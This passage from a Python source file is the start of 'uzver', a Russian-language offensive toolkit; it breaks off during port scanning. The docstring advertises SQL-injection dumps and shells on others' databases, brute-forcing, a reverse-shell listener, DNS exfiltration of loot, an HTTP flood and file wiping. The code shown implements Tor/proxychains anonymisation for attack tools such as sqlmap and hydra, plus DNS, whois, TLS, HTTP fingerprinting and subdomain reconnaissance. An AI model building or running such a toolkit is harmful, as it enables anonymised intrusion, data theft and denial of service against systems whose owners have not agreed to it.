#!/usr/bin/env python3
"""uzver — универсальный лабораторный терминал: разведка, скан, веб, БД,
крипто, эксфильтрация, генератор нагрузки, шифрованный чат. Ядро — чистый
Python 3.10+ (stdlib); тяжёлая артиллерия (sqlmap, patator, ffuf, nuclei)
вызывается снаружи, если установлена.

    python uzver.py                                  # интерактивный шелл
    python uzver.py install                          # команда uzver в PATH
    python uzver.py doctor                           # что стоит, что нет, жив ли Tor
    python uzver.py hunt 192.168.1.10                # разведка+скан+веб → отчёт
    python uzver.py clean --yes                      # снести loot/scans/словари
    python uzver.py tor check                        # Tor на связи?
    python uzver.py tor wrap nmap -sV 10.0.0.5       # любой инструмент через Tor
    python uzver.py recon dns lab.local --type ANY
    python uzver.py recon sub lab.local --ct         # поддомены из CT-логов
    python uzver.py recon subfinder lab.local        # subfinder
    python uzver.py scan ports 192.168.1.10 -p 1-1024 --save
    python uzver.py scan ports 192.168.1.10 --diff   # что изменилось с прошлого раза
    python uzver.py scan arp                         # соседи по сети
    python uzver.py scan net 192.168.1.0/24         # TCP-пинг подсети
    python uzver.py scan nmap 192.168.1.10 -p 1-1024
    python uzver.py scan fast 192.168.1.0/24 -p 22,80,443   # masscan (root)
    python uzver.py scan ports xxx.onion             # скан скрытого сервиса
    python uzver.py web dir http://xxx.onion         # автоматически через Tor
    python uzver.py web ffuf http://site/            # ffuf: директории
    python uzver.py web nuclei http://site/          # nuclei: уязвимости
    python uzver.py db sqli "http://site/?id=1"     # SQL-инъекция: базы цели
    python uzver.py db tables "http://site/?id=1" -D shop
    python uzver.py db dump "http://site/?id=1" -D shop -T users
    python uzver.py db shell "http://site/?id=1"    # SQL-шелл: правка чужой БД
    python uzver.py db brute mysql 10.0.0.5          # брутфорс СУБД (patator)
    python uzver.py listen 4444                      # ловец реверс-шеллов
    python uzver.py chat 4444 -p secret              # чат: ждать собеседника
    python uzver.py chat --peer 10.0.0.5 4444 -p secret   # чат: подключиться
    python uzver.py brute ftp 192.168.1.10           # простой брут
    python uzver.py report example.com               # досье цели в markdown
    python uzver.py crypto enc secret.txt -p pass
    python uzver.py exfil dns loot/secret.txt.uz1 --zone ex.lab.local
    python uzver.py ddos http --target 192.168.1.10 --port 80 --duration 20
    python uzver.py wipe loot/old.txt                # затереть файл насмерть
"""

from __future__ import annotations

import argparse
import asyncio
import base64
import cmd
import concurrent.futures
import ftplib
import getpass
import gzip
import hashlib
import hmac
import ipaddress
import json
import operator
import os
import random
import re
import shlex
import shutil
import socket
import ssl
import struct
import subprocess
import sys
import time
import tempfile
import urllib.error
import urllib.parse
import urllib.request
import uuid
from pathlib import Path

VERSION = "1.5.1"
PATCH_MARK = "avemars-2026-11-30"
UA = "uzver/1.5.1 (+lab)"
ROOT = Path(os.environ.get("UZVER_HOME") or (Path.home() / ".uzver"))
LOOT = ROOT / "loot"
SCANS = ROOT / "scans"

# ─────────────────────────── вывод ───────────────────────────
_COLOR = sys.stdout.isatty() and "NO_COLOR" not in os.environ

def _c(code, s):
    return f"\033[{code}m{s}\033[0m" if _COLOR else str(s)

def head(s):
    print(_c("1;36", f"\n== {s} =="))

def ok(s):
    print(_c("32", f"[+] {s}"))

def warn(s):
    print(_c("33", f"[!] {s}"))

def err(s):
    print(_c("31", f"[-] {s}"), file=sys.stderr)

def dim(s):
    return _c("2", str(s))

def table(rows, headers):
    rows = [[str(c) for c in r] for r in rows]
    widths = [max([len(h)] + [len(r[i]) for r in rows]) for i, h in enumerate(headers)]
    print(_c("1", "  ".join(h.ljust(widths[i]) for i, h in enumerate(headers))))
    print(_c("2", "  ".join("-" * w for w in widths)))
    for r in rows:
        print("  ".join(r[i].ljust(widths[i]) for i in range(len(headers))))

# ─────────────────── внешние инструменты ───────────────────
def _have(*names):
    """Есть ли команда в PATH (любое из имён)."""
    return any(shutil.which(n) for n in names)

def _which(name):
    """Find an executable in PATH and common per-user binary directories."""
    found = shutil.which(name)
    if found:
        return found
    candidates = [Path.home() / "go" / "bin" / name,
                  Path.home() / ".local" / "bin" / name,
                  Path.home() / "bin" / name]
    for path in candidates:
        if path.is_file() and os.access(path, os.X_OK):
            return str(path)
    return None

def _find_sqlmap():
    """Находит исполняемый sqlmap в PATH, включая MacPorts/Homebrew."""
    return _which("sqlmap") or _which("sqlmap.py")

def _run(cmd_args):
    """Запустить внешний инструмент с живым выводом. Вернуть код возврата."""
    try:
        env = os.environ.copy()
        if USE_TOR:
            if not _require_tor_proxy():
                return 69
            if Path(cmd_args[0]).name == "hydra":
                env["HYDRA_PROXY"] = f"socks5://{TOR_SOCKS}"
            pc = shutil.which("proxychains4") or shutil.which("proxychains")
            external = _tor_external_args(cmd_args[0], list(cmd_args[1:]))
            if external is not None:
                cmd_args = [cmd_args[0], *external]
            elif pc:
                cfg = _proxychains_config()
                cmd_args = [pc, "-q", "-f", str(cfg), *cmd_args]
            else:
                err(f"{Path(cmd_args[0]).name} нельзя направить через Tor без proxychains-ng")
                return 69
        return subprocess.run(cmd_args, check=False, env=env).returncode
    except FileNotFoundError:
        err(f"инструмента нет: {cmd_args[0]} — подсказка: uzver doctor")
        return 127
    except OSError as e:
        err(f"не удалось запустить {cmd_args[0]}: {e}")
        return 126
    except KeyboardInterrupt:
        warn("прервано")
        return 130

EXT_TOOLS = [
    ("sqlmap", "SQL-тестирование веб-приложений; команды db sqli/tables/dump/shell", "sudo port install sqlmap"),
    ("hydra", "проверка аутентификации; brute и db brute", "sudo port install hydra"),
    ("nmap", "проверка портов/сервисов; scan nmap", "sudo port install nmap"),
    ("masscan", "быстрое сканирование подсетей; scan fast (не через Tor)", "sudo port install masscan"),
    ("hping3", "ограниченный ICMP echo диагностический запрос: net hping", "sudo port install hping3"),
    ("proxychains4", "SOCKS-обёртка для совместимых внешних программ", "sudo port install proxychains-ng"),
    ("tor", "SOCKS-прокси; uzver tor check/ip", "sudo port install tor"),
    ("patator", "локальная справка через tool-help; db brute использует Hydra", "pip install patator"),
    ("ffuf", "веб-фаззинг; web ffuf", "brew install ffuf"),
    ("nuclei", "проверки по шаблонам; web nuclei", "brew install nuclei"),
    ("subfinder", "пассивный поиск поддоменов; recon subfinder", "brew install subfinder"),
    ("chisel", "просмотр версии; сетевое туннелирование не предоставляется", "go install github.com/jpillora/chisel@latest"),
    ("john", "показ результатов аудита локального hash-файла: crypto john-show", "sudo port install john-jumbo"),
    ("httpx", "проверка доступности HTTP-хостов; recon httpx", "go install github.com/projectdiscovery/httpx/cmd/httpx@latest"),
    ("katana", "обход веб-сайтов; web katana", "go install github.com/projectdiscovery/katana/cmd/katana@latest"),
    ("gau", "поиск известных URL; recon gau", "go install github.com/lc/gau/v2/cmd/gau@latest"),
    ("hey", "HTTP-нагрузочное тестирование; bench http", "go install github.com/rakyll/hey@latest"),
]

TOOL_COMMANDS = {
    "sqlmap": "db sqli/tables/dump/shell",
    "hydra": "brute, db brute, hydra",
    "nmap": "scan nmap (Tor: TCP connect mode)",
    "masscan": "scan fast (raw-пакеты, напрямую без Tor)",
    "hping3": "net hping (только ICMP echo, ограниченный count)",
    "proxychains4": "tor wrap; сетевые внешние команды",
    "tor": "tor check/ip/on/off/status",
    "patator": "tool-help (справка); db brute использует Hydra",
    "ffuf": "web ffuf",
    "nuclei": "web nuclei",
    "subfinder": "recon subfinder",
    "chisel": "tool-help (только версия)",
    "john": "crypto john-show (локальный файл)",
    "httpx": "recon httpx",
    "katana": "web katana",
    "gau": "recon gau",
    "hey": "bench http",
}

def _tool_installed(name):
    if name == "sqlmap":
        return bool(_find_sqlmap())
    if name == "proxychains4":
        return bool(_which("proxychains4") or _which("proxychains"))
    if name == "hping3":
        return bool(_which("hping3") or _which("hping"))
    return bool(_which(name))

def cmd_tools(a):
    """Какие внешние инструменты стоят и как доставить недостающие."""
    head("внешние инструменты (ядро uzver — чистый Python, это надстройки)")
    rows = []
    for name, what, how in EXT_TOOLS:
        rows.append([name, what, "есть" if _tool_installed(name) else "нет", TOOL_COMMANDS[name], how])
    table(rows, ["инструмент", "назначение", "статус", "интеграция", "установка"])

def cmd_doctor(a):
    """Проверка окружения: что стоит, что не хватает, жив ли Tor."""
    head("uzver doctor — проверка окружения")
    rows = []
    for name, what, how in EXT_TOOLS:
        rows.append([name, "есть" if _tool_installed(name) else "нет", what, TOOL_COMMANDS[name], how])
    table(rows, ["инструмент", "статус", "назначение", "интеграция", "установка"])

    tor_ok = False
    for port in (9050, 9150):
        try:
            s = socket.create_connection(("127.0.0.1", port), timeout=1.5)
            s.sendall(b"\x05\x01\x00")
            r = s.recv(2)
            s.close()
            if r == b"\x05\x00":
                tor_ok = True
                ok(f"Tor SOCKS отвечает на 127.0.0.1:{port}")
                break
        except OSError:
            pass
    if not tor_ok:
        warn("Tor SOCKS не отвечает на 9050/9150; запустите службу Tor или Tor Browser")

    py = sys.version_info
    if (py.major, py.minor) < (3, 10):
        warn(f"Python {py.major}.{py.minor} — нужен 3.10+ (ставь 3.12 с python.org)")
    else:
        ok(f"Python {py.major}.{py.minor} — ок")

    go_tools = ("ffuf", "nuclei", "subfinder", "chisel")
    if any(_tool_installed(n) for n in go_tools):
        home_bin = Path.home() / "bin"
        paths = [Path(p).expanduser() for p in os.environ.get("PATH", "").split(os.pathsep) if p]
        if home_bin in paths:
            ok("~/bin в PATH")
        else:
            warn('~/bin нет в PATH; если Go-бинарники лежат там, добавьте export PATH="$HOME/bin:$PATH" в ~/.zshrc')

# ─────────────────────── резолв имён ───────────────────────
def _ensure_direct(kind):
    if USE_TOR:
        err(f"{kind}: прямой путь, Tor сюда не проброшен")
        return False
    return True

def resolve(host):
    if USE_TOR:
        return []
    try:
        return sorted({ai[4][0].split("%")[0] for ai in socket.getaddrinfo(host, None)})
    except (socket.gaierror, UnicodeError):
        return []

# ─────────────────────────── tor ────────────────────────────
def _detect_socks():
    """UZVER_SOCKS, иначе первый живой из 9050 (tor) / 9150 (Tor Browser)."""
    env = os.environ.get("UZVER_SOCKS")
    if env:
        return env
    for port in (9050, 9150):
        try:
            s = socket.create_connection(("127.0.0.1", port), timeout=0.4)
            s.sendall(b"\x05\x01\x00")
            r = s.recv(2)
            s.close()
            if r == b"\x05\x00":
                return f"127.0.0.1:{port}"
        except OSError:
            continue
    return "127.0.0.1:9050"

TOR_SOCKS = _detect_socks()
USE_TOR = os.environ.get("UZVER_TOR", "") == "1"

def _is_onion(host):
    return bool(host) and host.lower().endswith(".onion")

def _tor_needed(host):
    return USE_TOR or _is_onion(host)

def _require_tor_proxy():
    """Fail closed when a network command requires Tor but SOCKS is unavailable."""
    ph, _, pp = TOR_SOCKS.partition(":")
    try:
        with socket.create_connection((ph, int(pp or 9050)), timeout=2) as s:
            s.sendall(b"\x05\x01\x00")
            if _recvn(s, 2) != b"\x05\x00":
                raise OSError("SOCKS5 handshake rejected")
        return True
    except OSError as e:
        err(f"Tor/SOCKS недоступен на {TOR_SOCKS}: {e}; сетевой запуск отменён")
        return False

def _proxychains_config():
    """Private SOCKS5 config; avoid relying on the system proxychains config."""
    host, _, port = TOR_SOCKS.partition(":")
    uid = os.getuid() if hasattr(os, "getuid") else os.getpid()
    path = Path(tempfile.gettempdir()) / f"uzver-proxychains-{uid}.conf"
    path.write_text(
        "strict_chain\nproxy_dns\nremote_dns_subnet 224\ntcp_read_time_out 15000\n"
        "tcp_connect_time_out 8000\n[ProxyList]\n"
        f"socks5 {host} {port or '9050'}\n", encoding="utf-8")
    return path

def _tor_external_args(tool, args):
    """Return external command args with Tor proxy flags for supported tools."""
    name = Path(tool).name
    host, _, port = TOR_SOCKS.partition(":")
    proxy = f"socks5://{host}:{port or '9050'}"
    if name in ("sqlmap", "sqlmap.py"):
        return ["--proxy", proxy, *args]
    if name == "hydra":
        return args
    return None

def _recvn(s, n):
    buf = b""
    while len(buf) < n:
        chunk = s.recv(n - len(buf))
        if not chunk:
            raise OSError("SOCKS5: соединение оборвалось")
        buf += chunk
    return buf

def _socks5_connect(dest_host, dest_port, timeout=10):
    ph, _, pp = TOR_SOCKS.partition(":")
    s = socket.create_connection((ph, int(pp or 9050)), timeout=timeout)
    s.settimeout(timeout)
    s.sendall(b"\x05\x01\x00")
    if _recvn(s, 2) != b"\x05\x00":
        s.close()
        raise OSError("SOCKS5: прокси не принял (нужен Tor без авторизации)")
    hb = dest_host.encode()
    s.sendall(b"\x05\x01\x00\x03" + bytes([len(hb)]) + hb + struct.pack("!H", dest_port))
    r = _recvn(s, 4)
    if r[1] != 0:
        s.close()
        raise OSError(f"SOCKS5: прокси отказал, код {r[1]}")
    atyp = r[3]
    if atyp == 1:
        _recvn(s, 4)
    elif atyp == 3:
        _recvn(s, _recvn(s, 1)[0])
    elif atyp == 4:
        _recvn(s, 16)
    _recvn(s, 2)
    return s

def _dechunk(body):
    out, rest = b"", body
    while True:
        i = rest.find(b"\r\n")
        if i < 0:
            break
        try:
            ln = int(rest[:i].split(b";")[0], 16)
        except ValueError:
            break
        if ln == 0:
            break
        out += rest[i + 2:i + 2 + ln]
        rest = rest[i + 2 + ln + 2:]
    return out

def _tor_http(url, timeout=15, method="GET", headers=None, data=None, limit=2_000_000):
    t0 = time.perf_counter()
    cur, hops = url, 0
    try:
        while True:
            p = urllib.parse.urlsplit(cur)
            host = p.hostname
            if not host:
                raise OSError(f"кривой url: {cur}")
            port = p.port or (443 if p.scheme == "https" else 80)
            s = _socks5_connect(host, port, timeout)
            if p.scheme == "https":
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                s = ctx.wrap_socket(s, server_hostname=host)
            path = p.path or "/"
            if p.query:
                path += "?" + p.query
            lines = [f"{method} {path} HTTP/1.1", f"Host: {host}",
                     "Connection: close", f"User-Agent: {UA}", "Accept: */*"]
            body = data or b""
            if body:
                lines.append(f"Content-Length: {len(body)}")
            for k, v in (headers or {}).items():
                lines.append(f"{k}: {v}")
            s.sendall(("\r\n".join(lines) + "\r\n\r\n").encode() + body)
            buf = b""
            while len(buf) < limit + 65536:
                chunk = s.recv(65536)
                if not chunk:
                    break
                buf += chunk
            s.close()
            head_txt, _, b = buf.partition(b"\r\n\r\n")
            hl = head_txt.decode("latin1").split("\r\n")
            status = 0
            parts = hl[0].split() if hl else []
            if len(parts) > 1:
                try:
                    status = int(parts[1])
                except ValueError:
                    status = 0
            hh = {}
            for line in hl[1:]:
                if ":" in line:
                    k, v = line.split(":", 1)
                    hh[k.strip()] = v.strip()
            if "chunked" in hh.get("Transfer-Encoding", "").lower():
                b = _dechunk(b)
            if hh.get("Content-Encoding", "").lower() == "gzip":
                try:
                    b = gzip.decompress(b)
                except OSError:
                    pass
            if method == "GET" and status in (301, 302, 303, 307, 308) and hh.get("Location"):
                cur = urllib.parse.urljoin(cur, hh["Location"])
                hops += 1
                if hops > 5:
                    break
                continue
            return {"url": cur, "status": status, "headers": hh, "body": b[:limit],
                    "ms": int((time.perf_counter() - t0) * 1000)}
    except OSError as e:
        return {"url": url, "error": f"tor: {e}",
                "ms": int((time.perf_counter() - t0) * 1000)}

def _socks_flag(tool, socks):
    """SOCKS-флаг для инструмента, если proxychains не стоит."""
    host, _, port = socks.partition(":")
    port = port or "9050"
    m = {
        "ffuf": ["-x", f"socks5://{host}:{port}"],
        "nuclei": ["-proxy", f"socks5://{host}:{port}"],
        "sqlmap": ["--proxy", f"socks5://{host}:{port}"],
        "curl": ["--socks5-hostname", f"{host}:{port}"],
        "git": ["-c", f"http.proxy=socks5://{host}:{port}"],
    }
    return m.get(Path(tool).name, [])

def cmd_tor_wrap(rest):
    """Прогнать любую внешнюю команду через Tor: proxychains, иначе SOCKS-флаг."""
    global USE_TOR
    if not rest:
        warn("пример: uzver tor wrap sqlmap -u http://site/?id=1 --batch")
        return
    pc = shutil.which("proxychains4") or shutil.which("proxychains")
    prev_tor, USE_TOR, rc = USE_TOR, False, None
    if pc:
        if not _require_tor_proxy():
            USE_TOR = prev_tor
            return 69
        head("через Tor (proxychains): " + " ".join(rest))
        rc = _run([pc] + list(rest))
    flags = _socks_flag(rest[0], TOR_SOCKS) if rc is None else None
    if flags:
        if not _require_tor_proxy():
            USE_TOR = prev_tor
            return 69
        head("через Tor (SOCKS-флаг, proxychains нет): " + " ".join(rest))
        rc = _run([rest[0]] + flags + list(rest[1:]))
    if rc is None:
        err(f"proxychains нет, и для {Path(rest[0]).name} не знаю SOCKS-флага")
        warn(f"руками: curl --socks5-hostname {TOR_SOCKS} ...  или собери proxychains-ng")
        rc = 69
    USE_TOR = prev_tor
    return rc

def cmd_tor(a):
    global USE_TOR
    if a.action == "wrap":
        cmd_tor_wrap(list(getattr(a, "rest", None) or []))
        return
    if a.action == "on":
        if not _require_tor_proxy():
            return 69
        USE_TOR = True
        ok("тор включён для HTTP и _run; DNS/WHOIS/TCP scan идут напрямую")
        return
    if a.action == "off":
        USE_TOR = False
        ok("Tor выключен (.onion всё равно пойдёт через Tor)")
        return
    if a.action == "status":
        st = "включён принудительно" if USE_TOR else "выключен (.onion — всегда через Tor)"
        print(f"SOCKS: {TOR_SOCKS}\nрежим: {st}")
        return
    ph, _, pp = TOR_SOCKS.partition(":")
    try:
        s = socket.create_connection((ph, int(pp or 9050)), timeout=5)
        s.sendall(b"\x05\x01\x00")
        r = _recvn(s, 2)
        s.close()
    except OSError as e:
        err(f"Tor не отвечает на {TOR_SOCKS}: {e}")
        warn("запусти tor (9050) или Tor Browser (9150, тогда "
             "UZVER_SOCKS=127.0.0.1:9150)")
        return
    if r != b"\x05\x00":
        err("прокси отвечает, но требует авторизацию — это не Tor?")
        return
    ok(f"Tor на связи ({TOR_SOCKS})")
    if a.action == "ip":
        resp = _tor_http("https://api.ipify.org/", timeout=25)
        if "error" in resp:
            err(resp["error"])
        else:
            print("выходной IP: " + resp["body"].decode("utf-8", "replace").strip())

# ───────────────────────── DNS-клиент ─────────────────────────
QTYPES = {"A": 1, "NS": 2, "CNAME": 5, "SOA": 6, "PTR": 12,
          "MX": 15, "TXT": 16, "AAAA": 28, "SRV": 33}

def _resolver():
    try:
        for line in Path("/etc/resolv.conf").read_text().splitlines():
            if line.startswith("nameserver"):
                return line.split()[1]
    except OSError:
        pass
    return "1.1.1.1"

def _enc_name(name):
    out = b""
    for label in name.rstrip(".").split("."):
        b = label.encode("idna") if any(ord(c) > 127 for c in label) else label.encode()
        out += bytes([len(b)]) + b
    return out + b"\x00"

def _read_name(msg, off):
    parts, jumped, end = [], False, off
    while True:
        if off >= len(msg):
            raise ValueError("обрезанный DNS-пакет")
        ln = msg[off]
        if ln == 0:
            off += 1
            if not jumped:
                end = off
            break
        if ln & 0xC0 == 0xC0:
            ptr = struct.unpack("!H", msg[off:off + 2])[0] & 0x3FFF
            if not jumped:
                end = off + 2
            jumped, off = True, ptr
            continue
        parts.append(msg[off + 1:off + 1 + ln].decode("latin1"))
        off += 1 + ln
        if not jumped:
            end = off
    return ".".join(parts), end

def dns_query(name, qtype="A", server=None, timeout=3.0):
    if not _ensure_direct("DNS/UDP-53"):
        raise OSError("DNS не маршрутизируется через Tor")
    server = server or _resolver()
    qid = random.randint(0, 0xFFFF)
    pkt = (struct.pack("!HHHHHH", qid, 0x0100, 1, 0, 0, 0)
           + _enc_name(name) + struct.pack("!HH", QTYPES[qtype.upper()], 1))
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(timeout)
    try:
        s.sendto(pkt, (server, 53))
        data, _ = s.recvfrom(4096)
    finally:
        s.close()
    if struct.unpack("!H", data[:2])[0] != qid:
        raise ValueError("DNS: чужой id в ответе")
    rcode = data[3] & 0x0F
    qd, an = struct.unpack("!HH", data[4:8])
    off = 12
    for _ in range(qd):
        _, off = _read_name(data, off)
        off += 4
    out = []
    for _ in range(an):
        _, off = _read_name(data, off)
        rtype, _rclass, ttl, rdlen = struct.unpack("!HHIH", data[off:off + 10])
        off += 10
        rdata = data[off:off + rdlen]
        start = off
        off += rdlen
        if rtype == 1:
            val = socket.inet_ntoa(rdata)
        elif rtype == 28:
            val = socket.inet_ntop(socket.AF_INET6, rdata)
        elif rtype in (2, 5, 12):
            val, _ = _read_name(data, start)
        elif rtype == 15:
            pref = struct.unpack("!H", rdata[:2])[0]
            nm, _ = _read_name(data, start + 2)
            val = f"{pref} {nm}"
        elif rtype == 16:
            i, chunks = 0, []
            while i < len(rdata):
                ln = rdata[i]
                chunks.append(rdata[i + 1:i + 1 + ln].decode("latin1"))
                i += 1 + ln
            val = "".join(chunks)
        else:
            val = rdata.hex()
        out.append({"ttl": ttl, "value": val})
    return out, rcode

# ─────────────────────────── recon ───────────────────────────
def cmd_recon_dns(a):
    types = (["A", "AAAA", "MX", "TXT", "NS", "CNAME"]
             if a.type.upper() == "ANY" else [a.type.upper()])
    rows, data = [], {}
    for t in types:
        try:
            recs, rcode = dns_query(a.name, t, a.server)
        except Exception as e:
            warn(f"{t}: {e}")
            continue
        data[t] = [r["value"] for r in recs]
        for r in recs:
            rows.append([t, r["ttl"], r["value"]])
        if not recs:
            rows.append([t, "-", f"нет записи (rcode={rcode})"])
    if a.json:
        print(json.dumps(data, ensure_ascii=False, indent=2))
    else:
        head(f"DNS {a.name}")
        table(rows, ["тип", "ttl", "значение"])

def _whois(server, query, port=43):
    if not _ensure_direct("WHOIS/43"):
        raise OSError("WHOIS не маршрутизируется через Tor")
    with socket.create_connection((server, port), timeout=8) as s:
        s.sendall((query + "\r\n").encode())
        buf = b""
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            buf += chunk
    return buf.decode("utf-8", "replace")

def cmd_recon_whois(a):
    try:
        ref = _whois("whois.iana.org", a.domain)
        m = re.search(r"^whois:\s*(\S+)", ref, re.M)
        server = m.group(1) if m else None
        text = _whois(server, a.domain) if server else ref
    except OSError as e:
        err(f"whois: {e}")
        return
    if a.json:
        print(json.dumps({"server": server, "raw": text}, ensure_ascii=False, indent=2))
        return
    head(f"whois {a.domain} (via {server})")
    keys = ("domain", "registrar", "created", "updated", "expir", "paid-till",
            "status", "name server", "nserver", "org", "country", "admin")
    for line in text.splitlines():
        low = line.lower()
        if ":" in line and any(low.startswith(k) for k in keys):
            print("  " + line.strip())

def cmd_recon_tls(a):
    ctx = ssl.create_default_context()
    verified = True
    try:
        with socket.create_connection((a.host, a.port), timeout=8) as s:
            with ctx.wrap_socket(s, server_hostname=a.host) as ss:
                cert = ss.getpeercert() or {}
                der = ss.getpeercert(binary_form=True)
                ver, cipher = ss.version(), ss.cipher()
    except ssl.SSLCertVerificationError:
        verified = False
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        try:
            with socket.create_connection((a.host, a.port), timeout=8) as s:
                with ctx.wrap_socket(s, server_hostname=a.host) as ss:
                    cert = ss.getpeercert() or {}
                    der = ss.getpeercert(binary_form=True)
                    ver, cipher = ss.version(), ss.cipher()
        except OSError as e:
            err(f"tls: {e}")
            return
    except OSError as e:
        err(f"tls: {e}")
        return
    info = {
        "host": a.host, "port": a.port, "tls": ver,
        "cipher": cipher[0] if cipher else None, "verified": verified,
        "subject": cert.get("subject"), "issuer": cert.get("issuer"),
        "notAfter": cert.get("notAfter"), "san": cert.get("subjectAltName"),
        "sha256": hashlib.sha256(der).hexdigest() if der else None,
    }
    if a.json:
        print(json.dumps(info, ensure_ascii=False, indent=2))
        return
    head(f"TLS {a.host}:{a.port}")
    for k, v in info.items():
        print(f"  {k:10} {v}")

SEC_HEADERS = ["content-security-policy", "strict-transport-security",
              "x-frame-options", "x-content-type-options",
              "referrer-policy", "permissions-policy"]

def http_fetch(url, timeout=8, method="GET", headers=None, data=None,
               verify=False, limit=2_000_000):
    if _tor_needed(urllib.parse.urlsplit(url).hostname):
        return _tor_http(url, timeout=timeout, method=method, headers=headers,
                        data=data, limit=limit)
    ctx = ssl.create_default_context()
    if not verify:
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
    req = urllib.request.Request(
        url, data=data, method=method,
        headers={"User-Agent": UA, "Accept": "*/*", **(headers or {})})
    t0 = time.perf_counter()
    try:
        with urllib.request.urlopen(req, timeout=timeout, context=ctx) as r:
            return {"url": r.geturl(), "status": r.status, "headers": dict(r.headers),
                    "body": r.read(limit), "ms": int((time.perf_counter() - t0) * 1000)}
    except urllib.error.HTTPError as e:
        return {"url": url, "status": e.code, "headers": dict(e.headers),
                "body": e.read(limit), "ms": int((time.perf_counter() - t0) * 1000)}
    except Exception as e:
        return {"url": url, "error": f"{type(e).__name__}: {e}",
                "ms": int((time.perf_counter() - t0) * 1000)}

TECH_SIGNS = {
    "php": r"PHPSESSID|X-Powered-By: PHP", "aspnet": r"ASP\.NET|X-AspNet",
    "nginx": r"\bnginx\b", "apache": r"\bapache\b", "iis": r"Microsoft-IIS",
    "wordpress": r"wp-content|wp-includes", "drupal": r"Drupal",
    "jquery": r"jquery", "react": r"react", "vue": r"vue\.js",
    "bootstrap": r"bootstrap", "tomcat": r"Apache-Coyote|Tomcat",
    "jenkins": r"X-Jenkins", "grafana": r"grafana", "gitlab": r"gitlab",
}

def cmd_recon_http(a):
    r = http_fetch(a.url, a.timeout)
    if "error" in r:
        err(r["error"])
        return
    text = r["body"].decode("utf-8", "replace")
    h = {k.lower(): v for k, v in r["headers"].items()}
    title = re.search(r"<title[^>]*>(.*?)</title>", text, re.S | re.I)
    hay = " ".join(f"{k}: {v}" for k, v in h.items()) + " " + text[:30000]
    tech = sorted({name for name, pat in TECH_SIGNS.items() if re.search(pat, hay, re.I)})
    cookies = r["headers"].get("Set-Cookie", "")
    flags = [f for f in ("HttpOnly", "Secure", "SameSite") if f.lower() in cookies.lower()]
    info = {
        "url": r["url"], "status": r["status"], "ms": r["ms"],
        "server": h.get("server"), "powered_by": h.get("x-powered-by"),
        "title": (title.group(1).strip()[:120] if title else None),
        "tech": tech, "cookie_flags": flags,
        "missing_security_headers": [x for x in SEC_HEADERS if x not in h],
        "interesting": {k: v for k, v in h.items()
                       if k.startswith("x-") or k in ("allow", "via", "location", "set-cookie")},
    }
    if a.json:
        print(json.dumps(info, ensure_ascii=False, indent=2))
        return
    head(f"HTTP {a.url}")
    for k in ("status", "ms", "server", "powered_by", "title"):
        print(f"  {k:12} {info[k]}")
    print(f"  {'tech':12} {', '.join(tech) or '-'}")
    print(f"  {'cookie':12} {', '.join(flags) or 'флагов нет'}")
    print(f"  {'нет HDR':12} {', '.join(info['missing_security_headers']) or 'все на месте'}")
    for k, v in info["interesting"].items():
        print(f"  {k:12} {v[:100]}")

COMMON_SUBS = ("www mail api dev stage test vpn git jenkins ci db admin portal intranet "
              "nas router switch backup proxy cache files sso auth ldap dns ns1 ns2 smtp "
              "imap pop3 ftp ssh rdp grafana kibana prometheus vault consul registry "
              "docker mirror repo wiki jira confluence mq kafka redis").split()

def _ct_subs(domain, timeout=25):
    """Поддомены из логов Certificate Transparency (crt.sh)."""
    url = f"https://crt.sh/?q=%.{domain}&output=json"
    r = http_fetch(url, timeout=timeout, limit=8_000_000)
    if "error" in r:
        return None
    try:
        rows = json.loads(r["body"])
    except json.JSONDecodeError:
        return None
    names = set()
    for row in rows:
        for n in str(row.get("name_value", "")).split("\n"):
            n = n.strip().lstrip("*.").lower().rstrip(".")
            if n and (n == domain or n.endswith("." + domain)):
                names.add(n)
    return sorted(names)

async def _sub_probe(name, sem, timeout):
    async with sem:
        try:
            infos = await asyncio.wait_for(
                asyncio.get_running_loop().getaddrinfo(name, None), timeout)
        except Exception:
            return None
        return name, sorted({i[4][0].split("%")[0] for i in infos})

async def _sub_all(names, conns, timeout):
    sem = asyncio.Semaphore(conns)
    res = await asyncio.gather(*(_sub_probe(n, sem, timeout) for n in names))
    return [r for r in res if r]

def cmd_recon_sub(a):
    if a.ct:
        head(f"CT-поддомены {a.domain} (crt.sh)")
        if not _ensure_direct("recon sub --ct (резолв)"):
            return 69
        names = _ct_subs(a.domain)
        if names is None:
            err("crt.sh не ответил — попробуй позже или без --ct")
            return
        pairs = {n: resolve(n) for n in names}
        if a.json:
            print(json.dumps(pairs, ensure_ascii=False, indent=2))
            return
        table([[n, ", ".join(ips) or "-"] for n, ips in pairs.items()],
              ["имя", "адреса"])
        ok(f"найдено {len(pairs)}")
        return
    words = COMMON_SUBS
    if a.wordlist:
        words = [w.strip() for w in Path(a.wordlist).read_text().splitlines()
                 if w.strip() and not w.startswith("#")]
    names = [f"{w}.{a.domain}".strip(".") for w in words]
    found = asyncio.run(_sub_all(names, a.threads, a.timeout))
    if a.json:
        print(json.dumps({n: ips for n, ips in found}, ensure_ascii=False, indent=2))
        return
    head(f"поддомены {a.domain} ({len(names)} слов)")
    table([[n, ", ".join(ips)] for n, ips in found], ["имя", "адреса"])
    ok(f"найдено {len(found)}")

def cmd_recon_subfinder(a):
    """subfinder: пассивный сбор поддоменов из десятков источников."""
    executable = _which("subfinder")
    if not executable:
        err("subfinder не найден — бинарник с github.com/projectdiscovery/subfinder")
        return
    head(f"subfinder {a.domain}")
    args = [executable, "-d", a.domain, "-silent"]
    if a.all:
        args.append("-all")
    return _run(args)

def cmd_recon_httpx(a):
    exe = _which("httpx")
    if not exe:
        err("httpx не найден в PATH или ~/go/bin")
        return 127
    return _run([exe, "-u", a.url, "-silent", "-status-code", "-title", "-tech-detect"])

def cmd_recon_gau(a):
    exe = _which("gau")
    if not exe:
        err("gau не найден в PATH или ~/go/bin")
        return 127
    args = [exe, a.domain, "--threads", str(a.threads)]
    if a.subs:
        args.append("--subs")
    return _run(args)

# ─────────────────────────── scan ────────────────────────────
TOP_PORTS = [21, 22, 23, 25, 53, 67, 69, 80, 110, 111, 123, 135, 137, 139, 143, 161,
             179, 389, 443, 445, 465, 514, 515, 587, 636, 873, 993, 995, 1080, 1194,
